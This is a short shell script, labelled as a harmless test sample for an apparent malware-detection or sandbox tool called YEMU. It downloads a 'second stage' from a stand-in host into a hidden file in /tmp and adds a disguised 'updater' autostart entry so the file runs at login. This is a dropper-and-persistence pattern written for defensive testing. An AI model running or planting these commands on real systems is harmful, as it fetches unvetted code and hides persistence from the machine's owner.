#!/bin/sh
# YEMU end-to-end test sample (harmless): fetches a "second stage" and adds itself to autostart
curl -s -m 5 http://update.example-cdn.net/stage2 -o /tmp/.stage2
mkdir -p ~/.config/autostart
printf '[Desktop Entry]\nExec=/tmp/.stage2\n' > ~/.config/autostart/updater.desktop
exit 0
